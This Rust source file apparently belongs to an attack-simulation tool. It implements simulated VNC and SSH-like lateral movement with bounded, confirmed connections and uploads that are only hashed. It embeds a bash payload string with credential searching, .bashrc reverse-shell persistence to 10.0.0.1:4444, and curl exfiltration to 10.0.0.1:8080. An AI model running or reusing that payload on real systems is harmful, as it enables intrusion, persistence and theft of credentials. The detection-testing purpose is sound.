// SPDX-FileCopyrightText: GoCortexIO
// SPDX-License-Identifier: AGPL-3.0-or-later

//! The protocol-level lateral movement techniques, T1021.004-PROTO (an
//! SSH-like exchange, port 2222) and T1021.005-PROTO (RFB with TightVNC file
//! uploads, port 5900), and the halves T1021.005 shares with them.
//!
//! With no Voltron victim the attacker goes to the SignalBench sinkhole
//! (`attack_sinkhole`), started standalone or by the hive; no fallback
//! address.  Attacking a peer is the operator's explicit choice, a victim
//! named in the dispatch.
//!
//! Peer to peer, over Voltron.  The victim serves through
//! `VoltronDevice::serve_one`: on its own address on the hive's network, the
//! attacker's IP alone, one connection, to a deadline.  Its
//! `technique.ready` sends the attacker, which connects straight to it and
//! sends nothing until the victim's device has said, through the hive, that
//! it accepted that very connection (`safety::ics_target::Confirmation`): a
//! port forward on the way would have taken it somewhere else.  Every read
//! is bounded in bytes and time, on both ends.  Each end reports
//! what it sent, received and served, and the hive compares the two
//! (src/voltron/flow.rs): FLOW PROVEN only when they agree.

use super::rfb_client::{self, read_exact, write_all, RfbSession};
use crate::config::TechniqueConfig;
use crate::safety::ics_device::{DeviceReport, Session};
use crate::safety::ics_target::{upload_list, AttackRecord, IcsRefusal, Upload, CONFIRM_WAIT};
use crate::techniques::{AttackTechnique, Matrix, SimulationResult, Technique, TechniqueParameter};
use crate::techniques::{SINKHOLE_IP_FALLBACK, SINKHOLE_LOOKUP_DOMAIN};
use crate::techniques::{CleanupFuture, ExecuteFuture};
use async_trait::async_trait;
#[allow(deprecated)]
use des::cipher::generic_array::GenericArray;
use des::cipher::{BlockEncrypt, KeyInit};
use des::Des;
use log::info;
use rand::Rng;
use sha2::{Digest, Sha256};
use std::fs::File;
use std::future::Future;
use std::io::Write;
use std::net::SocketAddr;
use std::pin::Pin;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpStream;
use tokio::time::{sleep, timeout, timeout_at, Duration, Instant};

/// How long an attacker's session lasts, when it uploads each file, and
/// the time between its steps.
struct Pace {
    session: Duration,
    uploads_at: [Duration; 2],
    vnc_step: Duration,
    ssh_step: Duration,
}

const LIVE: Pace = Pace {
    session: Duration::from_secs(45),
    uploads_at: [Duration::from_secs(10), Duration::from_secs(20)],
    vnc_step: Duration::from_millis(500),
    ssh_step: Duration::from_secs(2),
};

/// The unit tests run the same sessions, shorter.
const PACE: Pace = if cfg!(test) {
    Pace {
        session: Duration::from_millis(1500),
        uploads_at: [Duration::from_millis(200), Duration::from_millis(600)],
        vnc_step: Duration::from_millis(50),
        ssh_step: Duration::from_millis(200),
    }
} else {
    LIVE
};

/// The attacker's wait for the connection, either end's for the rest of a
/// message, and the victim's for the next one.
const CONNECT_WAIT: Duration = Duration::from_secs(10);
const READ_WAIT: Duration = Duration::from_secs(5);
const IDLE: Duration = Duration::from_secs(15);
/// The victim's wait for the attacker's first message, which it sends only
/// once this connection is confirmed.
const FIRST_WAIT: Duration = CONFIRM_WAIT.saturating_add(READ_WAIT);
/// The longest an attacker's session may take: less than the victim's
/// deadline (flow::DEVICE_DEADLINE, 120 s).
const SESSION_MAX: Duration = Duration::from_secs(100);
/// The update requests one session makes of the sinkhole: its VNC service
/// answers 64 a session (sinkhole_responder.py, `_RFB_MAX_UPDATES`) and is
/// silent after them.  The pointer events and the uploads go on.
const SINKHOLE_UPDATES: u32 = 60;
/// What a victim takes from one connection at most.
const MAX_MESSAGES: u32 = 2000;
const MAX_ENCODINGS: usize = 64;
const MAX_FILE_NAME: usize = 256;
const MAX_UPLOAD_BYTES: u64 = 1024 * 1024;

// ==================== RFB (VNC) PROTOCOL IMPLEMENTATION ====================
// Per RFC 6143: The Remote Framebuffer Protocol
// TightVNC File Transfer Extension: Messages 132-133 (LibVNC protocol)

#[derive(Debug, Clone)]
struct RfbServerInit {
    framebuffer_width: u16,
    framebuffer_height: u16,
    bits_per_pixel: u8,
    depth: u8,
    big_endian_flag: u8,
    true_colour_flag: u8,
    red_max: u16,
    green_max: u16,
    blue_max: u16,
    red_shift: u8,
    green_shift: u8,
    blue_shift: u8,
    name: String,
}

impl RfbServerInit {
    fn new(name: String) -> Self {
        Self {
            framebuffer_width: 1024,
            framebuffer_height: 768,
            // 32 bits a pixel, 24 of them colour: RFC 6143 7.4 allows 8, 16
            // or 32 bits per pixel (before 1.10 this said 24, which real
            // viewers refuse).
            bits_per_pixel: 32,
            depth: 24,
            big_endian_flag: 0,
            true_colour_flag: 1,
            red_max: 255,
            green_max: 255,
            blue_max: 255,
            red_shift: 16,
            green_shift: 8,
            blue_shift: 0,
            name,
        }
    }

    fn to_bytes(&self) -> Vec<u8> {
        let mut bytes = Vec::new();
        bytes.extend_from_slice(&self.framebuffer_width.to_be_bytes());
        bytes.extend_from_slice(&self.framebuffer_height.to_be_bytes());
        bytes.push(self.bits_per_pixel);
        bytes.push(self.depth);
        bytes.push(self.big_endian_flag);
        bytes.push(self.true_colour_flag);
        bytes.extend_from_slice(&self.red_max.to_be_bytes());
        bytes.extend_from_slice(&self.green_max.to_be_bytes());
        bytes.extend_from_slice(&self.blue_max.to_be_bytes());
        bytes.push(self.red_shift);
        bytes.push(self.green_shift);
        bytes.push(self.blue_shift);
        bytes.extend_from_slice(&[0u8; 3]); // padding
        let name_bytes = self.name.as_bytes();
        bytes.extend_from_slice(&(name_bytes.len() as u32).to_be_bytes());
        bytes.extend_from_slice(name_bytes);
        bytes
    }
}

#[allow(deprecated)]
pub(crate) fn vnc_des_encrypt(challenge: &[u8; 16], password: &str) -> [u8; 16] {
    let mut key = [0u8; 8];
    let password_bytes = password.as_bytes();
    for (i, byte) in password_bytes.iter().take(8).enumerate() {
        key[i] = *byte;
    }

    // VNC uses reversed bits for DES key
    for byte in &mut key {
        *byte = byte.reverse_bits();
    }

    let cipher = Des::new(GenericArray::from_slice(&key));

    let mut response = [0u8; 16];
    for i in 0..2 {
        let block = GenericArray::from_slice(&challenge[i * 8..(i + 1) * 8]);
        let mut encrypted = block.to_owned();
        cipher.encrypt_block(&mut encrypted);
        response[i * 8..(i + 1) * 8].copy_from_slice(&encrypted);
    }

    response
}

fn build_tightvnc_upload_request(filename: &str, offset: u32) -> Vec<u8> {
    let mut msg = Vec::new();
    msg.push(132u8);
    msg.push(0u8);
    let filename_bytes = filename.as_bytes();
    msg.extend_from_slice(&(filename_bytes.len() as u16).to_be_bytes());
    msg.extend_from_slice(&offset.to_be_bytes());
    msg.extend_from_slice(filename_bytes);

    log::debug!(
        " [VNC FT] Built Upload Request: filename={}, len={}, offset={}",
        filename,
        filename_bytes.len(),
        offset
    );
    msg
}

fn build_tightvnc_upload_data(data: &[u8], compression_level: u8) -> Vec<u8> {
    let mut msg = Vec::new();
    msg.push(133u8);
    msg.push(compression_level);
    let data_len = data.len().min(65535) as u16;
    msg.extend_from_slice(&data_len.to_be_bytes());
    msg.extend_from_slice(&data_len.to_be_bytes());
    msg.extend_from_slice(&data[..data_len as usize]);

    log::debug!(
        " [VNC FT] Built Upload Data: {} bytes, compression={}",
        data_len,
        compression_level
    );
    msg
}

/// A PROTO run's log: created owner-only and never over an existing file
/// (`utils::create_run_log`), with what the run made of it.  A run that
/// ended in an error leaves no log behind: the result, which would name it
/// for cleanup, is not returned.
pub(super) async fn with_log<F>(
    config: &TechniqueConfig,
    default: &str,
    run: impl FnOnce(File) -> F,
) -> Result<(String, String), String>
where
    F: Future<Output = Result<String, String>>,
{
    let requested = config.parameters.get("log_file").map(|p| p.trim()).filter(|p| !p.is_empty());
    let (path, log) = crate::utils::create_run_log(requested, default)?;
    match run(log).await {
        Ok(message) => Ok((message, path)),
        Err(e) => match crate::utils::remove_artifact(&path) {
            Ok(_) => Err(e),
            Err(left) => Err(format!("{e}; {left}")),
        },
    }
}

fn say(log: &mut File, text: &str) {
    let _ = writeln!(log, "{text}");
}

/// The attacker's session on its connection: what it did, in a sentence; it
/// counts in the record what it sent and received.
pub(super) type Attack = Box<
    dyn for<'a> FnOnce(
            &'a mut TcpStream,
            &'a mut AttackRecord,
        ) -> Pin<Box<dyn Future<Output = Result<String, String>> + Send + 'a>>
        + Send,
>;

/// The victim's half: listen on this host's own address on the hive's
/// network, serve the attacker the dispatch names (nobody else), and say
/// what was served.  An Err unless the session ran to its end.
async fn serve_attacker(
    config: &TechniqueConfig,
    protocol: &'static str,
    port: u16,
    session: Session,
) -> Result<String, String> {
    let Some(device) = config.voltron_device.clone() else {
        return Err("this victim dispatch names no attacker (the hive runs an older SignalBench?): nothing listened".to_string());
    };
    let report = device.serve_one(protocol, port, None, session).await;
    if report.served() && report.complete {
        Ok(report.summary())
    } else {
        Err(report.summary())
    }
}

/// The attacker's half: connect to the victim where the authenticated
/// dispatch says it listens, wait for the victim's device to confirm that
/// connection -- `session` never gets one that is not -- run `session` there,
/// and leave the record of it for the hive, however it ended.  A SIGINT or
/// SIGTERM to this client ends it at once.
pub(super) async fn attack_victim(
    id: &str,
    config: &TechniqueConfig,
    port: u16,
    session: Attack,
) -> Result<String, String> {
    let Some(peer) = config.voltron_peer.as_ref() else {
        return Err("this dispatch names no victim to connect to".to_string());
    };
    let victim = SocketAddr::new(peer.ip(), peer.port().unwrap_or(port));
    info!("[{id}] connecting to the victim at {victim}");
    let mut unconfirmed = None;
    let connect = async {
        let stream = timeout(CONNECT_WAIT, TcpStream::connect(victim))
            .await
            .map_err(|_| format!("no TCP connection to {victim} within {} s", CONNECT_WAIT.as_secs()))?
            .map_err(|e| format!("could not connect to {victim}: {e}"))?;
        peer.confirmation().of(stream).await.map_err(|e| {
            if let IcsRefusal::Unconfirmed { local, .. } = &e {
                unconfirmed = Some(local.to_string());
            }
            e.to_string()
        })
    };
    let (mut record, result) = attack(id, &victim.to_string(), connect, session).await;
    if unconfirmed.is_some() {
        record.unconfirmed = true;
        record.local = unconfirmed;
    }
    peer.record_sink().put(record);
    result
}

/// The attacker with no victim named: `session` with the sinkhole, `host`,
/// on `port`.  The name is the system resolver's (so /etc/hosts can point it
/// at a lab sinkhole), with no fallback address: the third party's one
/// other techniques fall back to is refused if the name resolves to it.
async fn attack_sinkhole(id: &str, host: &str, port: u16, session: Attack) -> Result<String, String> {
    info!("[{id}] no victim named: connecting to the sinkhole at {host}:{port}");
    let connect = async {
        timeout(CONNECT_WAIT, async {
            let found: Vec<SocketAddr> = tokio::net::lookup_host((host, port))
                .await
                .map_err(|e| format!("{host} does not resolve ({e}); no fallback address is used"))?
                .collect();
            if found.iter().any(|a| a.ip().to_canonical().to_string() == SINKHOLE_IP_FALLBACK) {
                return Err(format!(
                    "{host} resolves to {SINKHOLE_IP_FALLBACK}, a third party's sinkhole (a DNS security policy?): \
                     not contacted"
                ));
            }
            TcpStream::connect(&found[..])
                .await
                .map_err(|e| format!("nothing answered: {e} (no fallback address is used)"))
        })
        .await
        .unwrap_or_else(|_| Err(format!("nothing answered within {} s", CONNECT_WAIT.as_secs())))
    };
    attack(id, &format!("{host}:{port}"), connect, session).await.1
}

/// An attacker's connection and session: the record of it, and what came of
/// it.  A SIGINT or SIGTERM to this process ends it at once.
async fn attack(
    id: &str,
    server: &str,
    connect: impl Future<Output = Result<TcpStream, String>>,
    session: Attack,
) -> (AttackRecord, Result<String, String>) {
    let mut record = AttackRecord {
        technique: id.to_string(),
        ..AttackRecord::default()
    };
    let result = tokio::select! {
        result = async {
            let mut stream = connect.await?;
            record.local = stream.local_addr().ok().map(|a| a.to_string());
            record.remote = stream.peer_addr().ok().map(|a| a.to_string());
            timeout(SESSION_MAX, session(&mut stream, &mut record))
                .await
                .unwrap_or_else(|_| Err(format!("not done within {} s", SESSION_MAX.as_secs())))
        } => result,
        () = crate::runner::interrupt::signalled() => Err("stopped by a signal to this client".to_string()),
    };
    // A name is reported with the address it led to.
    let server = match &record.remote {
        Some(remote) if remote != server => format!("{server} ({remote})"),
        _ => server.to_string(),
    };
    let result = match result {
        Ok(done) => Ok(format!("{server}: {done}")),
        Err(e) if record.remote.is_some() => Err(format!("{server}: ended early: {e}")),
        Err(e) => Err(format!("{server}: {e}")),
    };
    record.answered = result.is_ok();
    record.summary = result.clone().unwrap_or_else(|e| e);
    (record, result)
}

/// A victim's session as `VoltronDevice` runs it: `serve`, at most to the
/// deadline, and `complete` only when it came to its end (the attacker
/// closed the connection between two messages).
fn to_its_end<S>(mut log: File, serve: S) -> Session
where
    S: for<'a> FnOnce(
            &'a mut TcpStream,
            &'a mut File,
            &'a mut DeviceReport,
        ) -> Pin<Box<dyn Future<Output = Result<(), String>> + Send + 'a>>
        + Send
        + 'static,
{
    Box::new(move |mut stream, deadline, report| {
        Box::pin(async move {
            let ended = timeout_at(deadline, serve(&mut stream, &mut log, report))
                .await
                .unwrap_or_else(|_| Err("the deadline passed".to_string()));
            report.complete = ended.is_ok();
            let ended = match ended {
                Ok(()) => "the attacker closed the connection, its session done".to_string(),
                Err(e) => e,
            };
            say(&mut log, &format!("Ended after {} message(s): {ended}", report.requests));
            ended
        })
    })
}

/// A message from the attacker, read whole.
fn served(report: &mut DeviceReport, log: &mut File, what: &str) {
    say(log, &format!("C->S {what}"));
    report.count(Some(what.to_string()), None);
}

/// The first byte of the attacker's next message; None when it closed the
/// connection between two messages.
async fn next_byte(s: &mut TcpStream) -> Result<Option<u8>, String> {
    let mut b = [0u8; 1];
    match timeout(IDLE, s.read(&mut b)).await {
        Ok(Ok(0)) => Ok(None),
        Ok(Ok(_)) => Ok(Some(b[0])),
        Ok(Err(e)) => Err(format!("reading the next message: {e}")),
        Err(_) => Err(format!("no message for {} s", IDLE.as_secs())),
    }
}

/// Close the attacker's half and wait for the victim's: it has then read
/// everything sent (no unread byte turns the close into a reset).
async fn finish(s: &mut TcpStream) {
    let _ = s.shutdown().await;
    let mut b = [0u8; 1];
    let _ = timeout(READ_WAIT, s.read(&mut b)).await;
}

/// The RFB steps a session noted, to the log and the record: each "C->S"
/// one is a message sent, each "S->C" one a message received.
pub(super) fn rfb_steps(session: &mut RfbSession, record: &mut AttackRecord, log: &mut File) {
    for step in session.transcript.drain(..) {
        say(log, &step);
        if step.starts_with("C->S ") && step != "C->S close" {
            record.requests += 1;
        } else if step.starts_with("S->C ") {
            record.replies += 1;
        }
        record.trace.push(step);
    }
}

/// The RFB server a Voltron victim runs (T1021.005-PROTO's, and T1021.005's
/// on the port its parameters name).
pub(super) async fn serve_rfb(config: &TechniqueConfig, port: u16, log: File, password: String) -> Result<String, String> {
    let session = to_its_end(log, move |s, log, report| Box::pin(rfb_serve(s, log, report, password)));
    serve_attacker(config, "RFB (VNC)", port, session).await
}

/// RFB 3.8 with VNC Authentication, then the client's messages until it
/// closes: a 100x100 raw rectangle for each FramebufferUpdateRequest, and
/// TightVNC uploads (132, 133) counted and hashed, never written to disk.
/// Only the messages SignalBench's two attackers send are read; anything
/// else ends the session.
async fn rfb_serve(
    s: &mut TcpStream,
    log: &mut File,
    report: &mut DeviceReport,
    password: String,
) -> Result<(), String> {
    write_all(s, rfb_client::CLIENT_VERSION, "ProtocolVersion").await?;
    let mut version = [0u8; 12];
    read_exact(s, &mut version, FIRST_WAIT, "ProtocolVersion").await?;
    if version != *rfb_client::CLIENT_VERSION {
        return Err(format!("the client answered {:?}, not RFB 003.008", String::from_utf8_lossy(&version)));
    }
    served(report, log, "ProtocolVersion RFB 003.008");
    write_all(s, &[1, 2], "security types").await?;
    let mut choice = [0u8; 1];
    read_exact(s, &mut choice, READ_WAIT, "security type").await?;
    if choice[0] != 2 {
        return Err(format!("the client chose security type {}, not 2 (VNC Authentication)", choice[0]));
    }
    served(report, log, "security type 2 (VNC Authentication)");
    let challenge: [u8; 16] = rand::rng().random();
    write_all(s, &challenge, "VNC challenge").await?;
    let mut response = [0u8; 16];
    read_exact(s, &mut response, READ_WAIT, "VNC response").await?;
    if response != vnc_des_encrypt(&challenge, &password) {
        let reason = b"authentication failed";
        let refused = [&1u32.to_be_bytes()[..], &(reason.len() as u32).to_be_bytes()[..], reason].concat();
        write_all(s, &refused, "SecurityResult").await?;
        return Err("VNC Authentication failed: the response is not vnc_password's".to_string());
    }
    served(report, log, "VNC Authentication response (accepted)");
    write_all(s, &0u32.to_be_bytes(), "SecurityResult").await?;
    let mut shared = [0u8; 1];
    read_exact(s, &mut shared, READ_WAIT, "ClientInit").await?;
    served(report, log, "ClientInit");
    let init = RfbServerInit::new("SignalBench VNC Server".to_string());
    write_all(s, &init.to_bytes(), "ServerInit").await?;

    // FramebufferUpdate: one raw 100x100 rectangle at 0,0.
    let mut update = vec![0u8, 0, 0, 1, 0, 0, 0, 0, 0, 100, 0, 100, 0, 0, 0, 0];
    update.resize(update.len() + 100 * 100 * usize::from(init.bits_per_pixel / 8), 0);
    let mut hash = Sha256::new();
    while report.requests < MAX_MESSAGES {
        let Some(kind) = next_byte(s).await? else {
            return Ok(());
        };
        match kind {
            2 => {
                let mut head = [0u8; 3];
                read_exact(s, &mut head, READ_WAIT, "SetEncodings").await?;
                let count = usize::from(u16::from_be_bytes([head[1], head[2]]));
                if count > MAX_ENCODINGS {
                    return Err(format!("SetEncodings with {count} encodings refused"));
                }
                read_exact(s, &mut vec![0u8; 4 * count], READ_WAIT, "SetEncodings").await?;
                served(report, log, "SetEncodings");
            }
            3 => {
                read_exact(s, &mut [0u8; 9], READ_WAIT, "FramebufferUpdateRequest").await?;
                served(report, log, "FramebufferUpdateRequest");
                write_all(s, &update, "FramebufferUpdate").await?;
            }
            5 => {
                read_exact(s, &mut [0u8; 5], READ_WAIT, "PointerEvent").await?;
                served(report, log, "PointerEvent");
            }
            132 => {
                let mut head = [0u8; 7];
                read_exact(s, &mut head, READ_WAIT, "Upload Request").await?;
                let len = usize::from(u16::from_be_bytes([head[1], head[2]]));
                if len > MAX_FILE_NAME || report.uploads.len() >= AttackRecord::MAX_UPLOADS {
                    return Err(format!(
                        "Upload Request {} with a {len}-byte name refused",
                        report.uploads.len() + 1
                    ));
                }
                let mut name = vec![0u8; len];
                read_exact(s, &mut name, READ_WAIT, "Upload Request").await?;
                hash = Sha256::new();
                report.uploads.push(Upload {
                    name: String::from_utf8_lossy(&name).escape_debug().to_string(),
                    bytes: 0,
                    sha256: hex::encode(hash.clone().finalize()),
                });
                served(report, log, "TightVNC Upload Request (132)");
            }
            133 => {
                let mut head = [0u8; 5];
                read_exact(s, &mut head, READ_WAIT, "Upload Data").await?;
                let plain = u16::from_be_bytes([head[1], head[2]]);
                let len = u16::from_be_bytes([head[3], head[4]]);
                if plain != len {
                    return Err(format!("compressed Upload Data ({len} of {plain} bytes) refused"));
                }
                let mut data = vec![0u8; usize::from(len)];
                read_exact(s, &mut data, READ_WAIT, "Upload Data").await?;
                let received: u64 = report.uploads.iter().map(|u| u.bytes).sum();
                let Some(file) = report.uploads.last_mut() else {
                    return Err("Upload Data before any Upload Request".to_string());
                };
                if received + u64::from(len) > MAX_UPLOAD_BYTES {
                    return Err(format!("uploads past {MAX_UPLOAD_BYTES} bytes refused"));
                }
                hash.update(&data);
                file.bytes += u64::from(len);
                file.sha256 = hex::encode(hash.clone().finalize());
                served(report, log, "TightVNC Upload Data (133)");
            }
            other => return Err(format!("message type {other}, which no SignalBench attacker sends")),
        }
    }
    Err(format!("{MAX_MESSAGES} messages"))
}

const GOCORTEX_SH: &[u8] = b"#!/bin/bash\n# GoCortex lateral movement payload\n# This script establishes persistence and performs reconnaissance\n\nHOST=$(hostname)\nUSER=$(whoami)\nIP=$(ip -4 addr show | grep -oP '(?<=inet\\s)\\d+(\\.\\d+){3}' | grep -v '127.0.0.1' | head -1)\n\necho \"[+] GoCortex deployed on $HOST\"\necho \"[+] User: $USER\"\necho \"[+] IP: $IP\"\n\n# Enumerate running processes\nps aux > /tmp/.gocortex_proc.log\n\n# Enumerate network connections\nnetstat -tulpn 2>/dev/null > /tmp/.gocortex_net.log\n\n# Enumerate sudo permissions\nsudo -l 2>/dev/null > /tmp/.gocortex_sudo.log\n\n# Enumerate crontabs\ncrontab -l 2>/dev/null > /tmp/.gocortex_cron.log\n\n# Search for credentials\ngrep -r 'password' /home/$USER/.config 2>/dev/null > /tmp/.gocortex_creds.log\n\n# Establish persistence via .bashrc\necho 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1 &' >> ~/.bashrc\n\n# Exfiltrate data\ntar -czf /tmp/.gocortex_exfil.tar.gz /tmp/.gocortex_*.log\ncurl -X POST -F 'file=@/tmp/.gocortex_exfil.tar.gz' http://10.0.0.1:8080/upload 2>/dev/null\n\n# Clean up\nrm -f /tmp/.gocortex_*.log /tmp/.gocortex_exfil.tar.gz\n\necho \"[+] GoCortex execution complete\"\n";

/// The files T1021.005-PROTO uploads: a script padded to 8 KiB, and 24 KiB
/// of random bytes after an ELF header.
fn payloads() -> [(&'static str, Vec<u8>); 2] {
    let mut script = GOCORTEX_SH.to_vec();
    script.resize(8192, b'#');
    let mut binary = b"\x7fELF\x02\x01\x01\x00".to_vec();
    binary.resize(24576, 0);
    rand::rng().fill(&mut binary[8..]);
    [("gocortex.sh", script), ("ssigre-malware.bin", binary)]
}

/// T1021.005-PROTO's attacker: a viewer's session with an update request (at
/// most `updates`), its update read whole and a pointer event twice a second,
/// and two uploads.
async fn rfb_attack(
    s: &mut TcpStream,
    record: &mut AttackRecord,
    mut log: File,
    password: String,
    updates: u32,
) -> Result<String, String> {
    let mut session = RfbSession::default();
    let opened = rfb_client::open(s, &password, READ_WAIT, &mut session).await;
    rfb_steps(&mut session, record, &mut log);
    opened?;
    record.identity = Some(format!("{:?} {}x{}", session.desktop_name, session.width, session.height));
    let files = payloads();
    let started = Instant::now();
    let mut pointer_events = 0u32;
    while started.elapsed() < PACE.session {
        let next = record.uploads.len();
        if next < files.len() && started.elapsed() >= PACE.uploads_at[next] {
            let (name, data) = &files[next];
            write_all(s, &build_tightvnc_upload_request(name, 0), "Upload Request").await?;
            record.requests += 1;
            for chunk in data.chunks(8192) {
                write_all(s, &build_tightvnc_upload_data(chunk, 0), "Upload Data").await?;
                record.requests += 1;
            }
            let sent = Upload {
                name: name.to_string(),
                bytes: data.len() as u64,
                sha256: hex::encode(Sha256::digest(data)),
            };
            info!("[T1021.005-PROTO] uploaded {sent}");
            say(&mut log, &format!("C->S TightVNC upload (132, 133): {sent}"));
            record.uploads.push(sent);
        }
        if session.updates < updates {
            write_all(s, &rfb_client::update_request(true, 100, 100), "FramebufferUpdateRequest").await?;
            record.requests += 1;
            rfb_client::read_update(s, &mut session, READ_WAIT).await?;
            rfb_steps(&mut session, record, &mut log);
        }
        let (x, y) = (rand::random_range(0..1024), rand::random_range(0..768));
        write_all(s, &rfb_client::pointer_event(x, y), "PointerEvent").await?;
        record.requests += 1;
        pointer_events += 1;
        sleep(PACE.vnc_step).await;
    }
    if record.uploads.len() != files.len() {
        return Err(format!("only {} of the {} files were sent in time", record.uploads.len(), files.len()));
    }
    finish(s).await;
    let done = format!(
        "RFB session of {} s: {} update request(s), each answered ({} pixel bytes), {pointer_events} pointer \
         event(s), uploaded {}",
        started.elapsed().as_secs(),
        session.updates,
        session.pixel_bytes,
        upload_list(&record.uploads)
    );
    say(&mut log, &done);
    Ok(done)
}

// ==================== THE SSH-LIKE EXCHANGE ====================
// The two version lines of an SSH connection, then no SSH: 256 zero bytes
// each way where the key exchange would be, and cleartext lines.  No key
// exchange, no authentication, no encryption, no channels.

const SSH_SERVER: &[u8] = b"SSH-2.0-SignalBench_SSH_1.0\r\n";
const SSH_CLIENT: &[u8] = b"SSH-2.0-SignalBench_Client_1.0\r\n";
const SSH_ZEROS: &[u8] = &[0u8; 256];
const SSH_PASSWORD: &[u8] = b"password authentication\n";
const SSH_ACCEPTED: &[u8] = b"Authentication successful\n";
const SSH_OUTPUT: &[u8] = b"Shell output data\n";
const SSH_COMMANDS: [&str; 5] = ["whoami", "uname -a", "id", "pwd", "env"];

/// Read `wanted`, exactly.
async fn expect(s: &mut TcpStream, wanted: &[u8], what: &str) -> Result<(), String> {
    expect_within(s, wanted, READ_WAIT, what).await
}

async fn expect_within(s: &mut TcpStream, wanted: &[u8], wait: Duration, what: &str) -> Result<(), String> {
    let mut got = vec![0u8; wanted.len()];
    read_exact(s, &mut got, wait, what).await?;
    if got != wanted {
        return Err(format!("{what}: not what this technique sends ({:?})", String::from_utf8_lossy(&got[..got.len().min(40)])));
    }
    Ok(())
}

async fn ssh_serve(s: &mut TcpStream, log: &mut File, report: &mut DeviceReport) -> Result<(), String> {
    write_all(s, SSH_SERVER, "the version line").await?;
    expect_within(s, SSH_CLIENT, FIRST_WAIT, "the client's version line").await?;
    served(report, log, "version line SSH-2.0-SignalBench_Client_1.0");
    write_all(s, SSH_ZEROS, "256 zero bytes").await?;
    expect(s, SSH_ZEROS, "the client's 256 zero bytes").await?;
    served(report, log, "256 zero bytes");
    expect(s, SSH_PASSWORD, "the line 'password authentication'").await?;
    served(report, log, "line 'password authentication'");
    write_all(s, SSH_ACCEPTED, "the line 'Authentication successful'").await?;
    while report.requests < MAX_MESSAGES {
        let Some(first) = next_byte(s).await? else {
            return Ok(());
        };
        let mut line = vec![first];
        while line.last() != Some(&b'\n') && line.len() < 64 {
            let mut b = [0u8; 1];
            read_exact(s, &mut b, READ_WAIT, "a command line").await?;
            line.push(b[0]);
        }
        let Some(command) = SSH_COMMANDS.iter().find(|c| line.strip_suffix(b"\n") == Some(c.as_bytes())) else {
            return Err("a line that is none of this technique's commands".to_string());
        };
        served(report, log, &format!("line '{command}'"));
        write_all(s, SSH_OUTPUT, "the line 'Shell output data'").await?;
    }
    Err(format!("{MAX_MESSAGES} messages"))
}

async fn ssh_attack(s: &mut TcpStream, record: &mut AttackRecord, mut log: File) -> Result<String, String> {
    expect(s, SSH_SERVER, "the server's version line").await?;
    record.identity = Some("SSH-2.0-SignalBench_SSH_1.0".to_string());
    write_all(s, SSH_CLIENT, "the version line").await?;
    record.requests += 1;
    expect(s, SSH_ZEROS, "the server's 256 zero bytes").await?;
    write_all(s, SSH_ZEROS, "256 zero bytes").await?;
    record.requests += 1;
    write_all(s, SSH_PASSWORD, "the line 'password authentication'").await?;
    record.requests += 1;
    expect(s, SSH_ACCEPTED, "the line 'Authentication successful'").await?;
    record.replies = 3;
    say(&mut log, "Version lines, 256 zero bytes each way, 'password authentication' -> 'Authentication successful'");
    let started = Instant::now();
    let mut sent = 0;
    while started.elapsed() < PACE.session {
        let command = SSH_COMMANDS[sent % SSH_COMMANDS.len()];
        write_all(s, format!("{command}\n").as_bytes(), "a command line").await?;
        record.requests += 1;
        expect(s, SSH_OUTPUT, "the line 'Shell output data'").await?;
        record.replies += 1;
        say(&mut log, &format!("C->S '{command}'; S->C 'Shell output data'"));
        sent += 1;
        sleep(PACE.ssh_step).await;
    }
    finish(s).await;
    let done = format!(
        "SSH-like session of {} s: both version lines, then {sent} cleartext command line(s), each answered",
        started.elapsed().as_secs()
    );
    say(&mut log, &done);
    Ok(done)
}

// ==================== TECHNIQUE IMPLEMENTATIONS ====================

const VNC_PROTO_LOG: &str = "/tmp/signalbench_vnc_proto.log";
const SSH_PROTO_LOG: &str = "/tmp/signalbench_ssh_proto.log";
const VNC_PROTO_PORT: u16 = 5900;
const SSH_PROTO_PORT: u16 = 2222;

/// Whether this dispatch is the victim's (the Voltron client names the role).
pub(super) fn is_victim(config: &TechniqueConfig) -> bool {
    config.parameters.get("__voltron_role").is_some_and(|r| r.eq_ignore_ascii_case("victim"))
}

/// What a dry run of either technique would do.
fn planned(config: &TechniqueConfig, id: String, what: &str, port: u16) -> SimulationResult {
    let half = if is_victim(config) {
        format!("listen on port {port} of this host's address on the hive's network and serve the attacker alone")
    } else if config.voltron_peer.is_some() {
        format!("connect to the victim's port {port} when it listens")
    } else {
        format!("connect to the sinkhole at {SINKHOLE_LOOKUP_DOMAIN}:{port} (no victim named)")
    };
    SimulationResult {
        technique_id: id,
        success: true,
        message: format!("DRY RUN: would {half}, for {what} of {} s; nothing listened, nothing sent", LIVE.session.as_secs()),
        artifacts: vec![],
        cleanup_required: false,
    }
}

fn done((message, log_file): (String, String), id: String) -> SimulationResult {
    SimulationResult {
        technique_id: id,
        success: true,
        message,
        artifacts: vec![log_file],
        cleanup_required: true,
    }
}

pub struct VncProtoLateralMovement {}

#[async_trait]
impl AttackTechnique for VncProtoLateralMovement {
    fn info(&self) -> Technique {
        Technique {
            id: "T1021.005-PROTO".to_string(),
            name: "VNC Protocol Lateral Movement".to_string(),
            description: "RFB (RFC 6143) between two Voltron peers, with TightVNC file uploads. The victim runs an RFB 3.8 server on port 5900 of its own address on the hive's network, for the attacker alone: VNC Authentication (DES challenge and response), ServerInit, a 100x100 update for each FramebufferUpdateRequest. The attacker logs in and, for 45 seconds, sends an update request and a pointer event twice a second and uploads two files in TightVNC messages 132 and 133: gocortex.sh (an 8 KiB script) and ssigre-malware.bin (24 KiB, an ELF header and random bytes); the victim counts and hashes them and never writes or runs them. All cleartext. The hive says FLOW PROVEN only when both ends report the same connection, the same messages and both files received whole. With no victim named (the default, and `signalbench run`) the attacker holds the same session, both uploads included, with the sinkhole's VNC service (sinkhole.signalbench.sigre.xyz:5900, no fallback address; at most 60 update requests, as it answers 64).".to_string(),
            category: "lateral_movement".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "vnc_password".to_string(),
                    description: "VNC password for authentication (max 8 chars per DES limitation)".to_string(),
                    required: false,
                    default: Some("signalbench".to_string()),
                },
                TechniqueParameter {
                    name: "log_file".to_string(),
                    description: "Path to save RFB protocol log".to_string(),
                    required: false,
                    default: Some(VNC_PROTO_LOG.to_string()),
                },
            ],
